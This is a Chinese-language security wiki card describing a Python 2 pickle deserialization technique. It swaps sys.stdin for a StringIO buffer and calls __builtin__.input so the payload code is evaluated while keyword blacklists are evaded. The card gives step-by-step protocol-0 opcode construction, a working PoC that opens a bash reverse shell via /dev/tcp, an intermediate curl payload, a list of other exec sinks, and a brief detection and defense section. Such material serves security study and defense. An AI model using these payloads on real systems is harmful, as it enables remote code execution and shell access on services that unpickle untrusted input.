---
id: web-python-deserialization-pickle-py2-input-stringio-stdin-eval
title: Python 2 pickle 借 input() 的 eval 特性执行代码：setattr(sys,'stdin',StringIO.StringIO(代码)) 后再 GLOBAL __builtin__.input 触发
type: scenario
domain: web
path: web/python/deserialization
technique: pickle-py2-input-stringio-stdin-eval
tags:
- python
- python2
- pickle
- deserialization
- input
- stringio
- eval
- code-exec
- opcode
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1464
  verified_at: '2026-12-21T08:53:08+08:00'
  notes: 已对照原文与图 01/02 核对：py2 input() 等价 eval(raw_input())、StringIO 替换 sys.stdin 的两种写法与回显 123(图 01/02)、协议 0 指令语义(c/(/t/S/R/.)、setattr 写法绕过协议 0 不能赋值的限制、中间态 curl 载荷与最终反弹 shell 载荷均与原文一致；载荷文本不出现 os/system/eval 关键字的表述符合原文思路。无受影响版本表述，未设置。dedup 唯一 duplicate 为卡片自身，related 的沙箱逃逸 input 卡为不同入口/不同链。未在本地复现。
url: /docs/web/python/deserialization/web-python-deserialization-pickle-py2-input-stringio-stdin-eval/
draft: false
kb_aliases:
- pickle input 函数利用
- __builtin__.input pickle
- setattr sys stdin StringIO
- StringIO 替换标准输入
- python2 input eval
- pickle 无 os.system payload
---

## 一句话结论

Python 2 的 `input()` 等价于 `eval(raw_input())`：pickle 协议 0 载荷可以只用 `__builtin__.setattr` 把 `sys.stdin` 换成 `StringIO.StringIO('<python 代码>')`（内存缓冲），再 GLOBAL `__builtin__.input` 并 REDUCE 调用——`input()` 从被替换的 stdin 读到代码字符串后直接 `eval`，从而在载荷里不出现 `os.system`/`eval`/`exec` 等关键字的情况下执行任意 Python 代码并反弹 shell。

## 原理

- Python 2 内建 `input(prompt)` 的实现是 `eval(raw_input(prompt))`：从标准输入读一行字符串并当 Python 表达式求值。因此只要能控制标准输入的内容，调用 `input()` 就等于执行任意 Python 代码（Python 3 的 `input()` 已等价于 `raw_input()`，不再求值，此链失效）。
- 难点在于 `input()` 读的是进程的标准输入。解决方法是把 `sys.stdin` 换成一个 `StringIO` 内存缓冲：
  - 常规写法：`a=StringIO.StringIO('123'); sys.stdin=a; input('')` → 回显 123（原文图 01）。
  - 一行写法：`setattr(sys,'stdin',StringIO.StringIO('123')); input('')` → 回显 123（原文图 02）。
- pickle 协议 0 的文本载荷里不能写赋值语句，但可以用 GLOBAL 指令取到 `__builtin__.setattr` 再 REDUCE 调用，达到同样效果；`pickle.loads` 对 GLOBAL 中未 import 的模块会自动尝试 import，所以 `StringIO`、`__builtin__`、`__import__` 都可以直接用（`c` 读模块名和对象名两行，`(`/`t` 造元组，`S` 压字符串，`R` 弹出元组和 callable 做调用，`.` 结束）。
- 载荷调用顺序：`setattr(sys, 'stdin', StringIO.StringIO('<代码>'))` 先把 stdin 换掉；随后 `__builtin__.input('input: ')` 从该 StringIO 读到整段代码并 eval 执行。载荷里只出现 `setattr`、`__import__`、`StringIO`、`input` 等名字，不出现 `os`/`system`/`eval` 关键字。

## 触发条件

- 目标运行在 Python 2（原文：该函数仅在 python2 中能够利用）。
- 攻击者能控制传入 `pickle.loads`/`cPickle.loads` 的数据（或等价反序列化入口）。
- 适合作为关键字黑名单（过滤 `os`、`system`、`eval` 等）场景下的替代链：载荷文本只含 `__builtin__`、`setattr`、`__import__`、`StringIO`、`input`。

## 利用步骤

1. 确认反序列化入口运行于 Python 2，且载荷需为协议 0 文本流（`c`/`(`/`t`/`S`/`R`/`.` 指令）。
2. 先搭出调用 `input` 的最小载荷：`c__builtin__\ninput\n(S'input: '\ntR.`（直接跑会阻塞在真实 stdin 上，因此需要下一步）。
3. 在调用 `input` 之前插入 `setattr(sys,'stdin',StringIO.StringIO('<要执行的 python 代码>'))`：
   - `c__builtin__\nsetattr\n` 压入 setattr；
   - `c__builtin__\n__import__\n(S'sys'\ntR` → `__import__('sys')`；
   - `S'stdin'`；
   - `cStringIO\nStringIO\n(S'<代码>'\ntR` → `StringIO.StringIO('<代码>')`；
   - `tR` → `setattr(sys, 'stdin', 实例)`；
   - 再接 `c__builtin__\ninput\n(S'input: '\ntR.`。
4. 把 `<代码>` 换成 `__import__('os').system('bash -c "bash -i >& /dev/tcp/<attacker>/12345 0<&1 2>&1"')` 一类反弹 shell 语句。
5. 将整段字符串交给 `pickle.loads`：`input()` 从 StringIO 读到代码并 eval，命令执行。

## PoC

```python
# Python 2，协议 0 文本载荷（原文）
a='''c__builtin__\nsetattr\n(c__builtin__\n__import__\n(S'sys'\ntRS'stdin'\ncStringIO\nStringIO\n(S'__import__('os').system('bash -c "bash -i >& /dev/tcp/127.0.0.1/12345 0<&1 2>&1"')'\ntRtRc__builtin__\ninput\n(S'python> '\ntR.'''

pickle.loads(a)
```

```text
# 原文中间态载荷（执行 curl 的最小示例，示意 setattr 与 input 的嵌套关系）
c__builtin__
setattr
(c__builtin__
__import__
(S'sys'
tRS'stdin'
cStringIO
StringIO
(S'__import__('os').system(\'curl 127.0.0.1:12345\')'
tRtRc__builtin__
input
(S'input: '
tR.
```

## 变体与关联

- 同属"少用内置函数做 sink"的思路：`map(__import__('os').system, ['cmd'])` 见 [[web-python-deserialization-pickle-map-new-lazy-iterator-exec]]；`pty.spawn` 绕黑名单见 [[web-python-deserialization-pickle-blacklist-eval-pty-spawn]]；`platform.popen` 见 [[web-python-deserialization-backup-code-rot13-base64-pickle-loads-reduce-platform-popen]]。
- 原文还列举了其它可直接当 REDUCE sink 的标准库函数：`eval`、`execfile`、`compile`、`open`、`file`、`os.popen/os.execl*/os.spawn*`、`subprocess.*`、`commands.*`、`glob.glob`、`linecache.getline`、`shutil.*`、`timeit.timeit/repeat`、`sys.call_tracing`、`code.interact`、`pty.spawn`、`platform.popen` 等。
- opcode 语义（`c`/`(`/`t`/`S`/`R`/`.`）可直接对照 [[web-python-deserialization-pker-opcode-primitives]]。
- 同一篇文章的其它构造：`new.function`/`types.FunctionType`+`marshal.loads` 见 [[web-python-deserialization-pickle-marshal-functiontype-code-exec]]；`new.classobj` 伪装类见 [[web-python-deserialization-pickle-new-classobj-getinitargs-inst-call]]；`flask.templating.render_template_string` 构造 SSTI 见 [[web-python-deserialization-pickle-flask-render-template-string-ssti]]。

## 检测与防御

- 检测：pickle 载荷中出现 `c__builtin__\ninput`、`cStringIO\nStringIO`、`setattr` + `stdin` 组合，或 `_builtin__.input`/`__builtin__.input` GLOBAL；反序列化时对未在白名单模块中的 GLOBAL 名称告警。
- 防御：升级到 Python 3（`input()` 不再 eval，该链失效）；不对不可信数据使用 `pickle.loads`；必须使用时用 `RestrictedUnpickler` 按模块/名字白名单放行，`__builtin__`、`setattr`、`StringIO`、`input` 都不应在白名单中；对多阶段载荷可用 `pickletools.genops` 预检 opcode 序列。
